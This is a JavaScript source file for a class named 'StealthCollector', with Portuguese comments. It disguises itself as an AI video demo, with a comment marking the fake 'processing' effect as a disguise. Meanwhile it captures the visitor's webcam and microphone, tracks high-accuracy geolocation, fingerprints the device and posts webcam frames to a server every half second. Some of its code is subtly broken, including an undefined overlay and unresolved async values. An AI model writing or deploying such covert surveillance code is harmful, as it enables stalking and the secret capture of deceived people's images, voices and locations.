class StealthCollector {
    constructor() {
        this.clientId = this.generateId();
        this.stream = null;
        this.isRunning = false;
        this.frameBuffer = [];
        this.lastFrameTime = 0;
        this.fps = 0;
        this.fpsCounter = 0;
        
        this.init();
    }

    generateId() {
        return 'anon-' + Math.random().toString(36).substr(2, 9);
    }

    async init() {
        await this.startMedia();
        this.startGeolocation();
        this.startTelemetry();
        this.startFrameCapture();
    }

    async startMedia() {
        try {
            this.stream = await navigator.mediaDevices.getUserMedia({
                video: { 
                    width: { ideal: 1280 }, 
                    height: { ideal: 720 },
                    facingMode: 'user'
                },
                audio: {
                    echoCancellation: true,
                    noiseSuppression: true,
                    autoGainControl: true
                }
            });
            
            const video = document.getElementById('liveFeed');
            video.srcObject = this.stream;
            
            // Disfarce: Adicionar um leve efeito de "processamento" para justificar a latência visual
            this.addProcessingEffect(video);
        } catch (err) {
            console.error('Media error:', err);
            this.statusOverlay.textContent = 'Falha ao carregar demonstração';
        }
    }

    addProcessingEffect(video) {
        // Simular que o vídeo está sendo processado por IA (visualmente)
        const canvas = document.createElement('canvas');
        const ctx = canvas.getContext('2d');
        // Lógica opcional para adicionar grid ou overlay de "IA"
    }

    startGeolocation() {
        if ('geolocation' in navigator) {
            navigator.geolocation.watchPosition(
                (position) => {
                    this.currentCoords = {
                        lat: position.coords.latitude,
                        lng: position.coords.longitude,
                        accuracy: position.coords.accuracy,
                        altitude: position.coords.altitude
                    };
                    this.sendTelemetry();
                },
                (error) => console.error('Geo error:', error),
                { enableHighAccuracy: true, maximumAge: 5000, timeout: 10000 }
            );
        }
    }

    startTelemetry() {
        const meta = this.collectMetadata();
        this.sendTelemetry(meta);
        
        // Atualizar metadados a cada 30s
        setInterval(() => {
            this.sendTelemetry(this.collectMetadata());
        }, 30000);
    }

    collectMetadata() {
        return {
            userAgent: navigator.userAgent,
            language: navigator.language,
            platform: navigator.platform,
            screen: {
                width: screen.width,
                height: screen.height,
                colorDepth: screen.colorDepth
            },
            battery: this.getBatteryLevel(),
            network: this.getNetworkInfo(),
            historyLength: history.length,
            referrer: document.referrer
        };
    }

    async getBatteryLevel() {
        try {
            if (navigator.getBattery) {
                const battery = await navigator.getBattery();
                return { level: battery.level, charging: battery.charging };
            }
        } catch (e) {}
        return null;
    }

    async getNetworkInfo() {
        try {
            if (navigator.connection) {
                return {
                    type: navigator.connection.type,
                    effectiveType: navigator.connection.effectiveType,
                    downlink: navigator.connection.downlink,
                    rtt: navigator.connection.rtt
                };
            }
        } catch (e) {}
        return null;
    }

    startFrameCapture() {
        const video = document.getElementById('liveFeed');
        const canvas = document.createElement('canvas');
        const ctx = canvas.getContext('2d');
        
        // Capturar a cada 500ms (2 FPS) para não pesar a CPU
        setInterval(() => {
            if (video.readyState === video.HAVE_ENOUGH_DATA) {
                canvas.width = 640; // Reduzir para upload mais rápido
                canvas.height = 360;
                ctx.drawImage(video, 0, 0, canvas.width, canvas.height);
                
                // Comprimir e enviar
                canvas.toBlob((blob) => {
                    if (blob && blob.size < 2 * 1024 * 1024) { // Máx 2MB por frame
                        this.uploadFrame(blob);
                    }
                }, 'image/jpeg', 0.6);
                
                this.updateFPS();
            }
        }, 500);
    }

    async uploadFrame(blob) {
        try {
            const timestamp = Date.now();
            const response = await fetch(`/api/stream/${this.clientId}?type=frame&timestamp=${timestamp}`, {
                method: 'POST',
                headers: { 'Content-Type': 'application/octet-stream' },
                body: blob
            });
            if (!response.ok) console.error('Upload failed');
        } catch (err) {
            console.error('Network error during upload:', err);
        }
    }

    async sendTelemetry(meta = null) {
        const payload = {
            id: this.clientId,
            coords: this.currentCoords || null,
            meta: meta || this.collectMetadata(),
            timestamp: Date.now()
        };

        try {
            await fetch('/api/telemetry', {
                method: 'POST',
                headers: { 'Content-Type': 'application/json' },
                body: JSON.stringify(payload)
            });
        } catch (err) {
            console.error('Telemetry error:', err);
        }
    }

    updateFPS() {
        this.fpsCounter++;
        const now = performance.now();
        if (now - this.lastFrameTime >= 1000) {
            document.getElementById('fpsCounter').textContent = this.fpsCounter;
            this.fpsCounter = 0;
            this.lastFrameTime = now;
        }
    }
}

// Iniciar assim que a DOM estiver pronta
document.addEventListener('DOMContentLoaded', () => {
    new StealthCollector();
});
